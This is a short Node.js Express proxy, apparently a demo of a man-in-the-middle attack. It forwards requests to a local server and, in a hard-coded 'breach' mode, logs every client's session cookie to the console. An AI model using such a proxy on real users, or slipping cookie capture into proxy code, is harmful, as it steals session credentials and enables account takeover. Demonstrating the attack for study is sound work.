import express from "express";
import fetch from "node-fetch";

const app = express();

const mode = "breach"; // або "normal"

// Proxy endpoint
app.get("/*", async (req, res) => {
  const url = `http://localhost:3000${req.url}`;

  const response = await fetch(url, {
    headers: {
      cookie: req.headers.cookie || ""
    }
  });

  const data = await response.text();

  // 🔴 BREACH MODE (MITM sniffing)
  if (mode === "breach") {
    console.log("🔴 COOKIE SNIFFED:", req.headers.cookie);
  }

  res.send(data);
});

app.listen(8080, () => {
  console.log("Proxy running on 8080");
});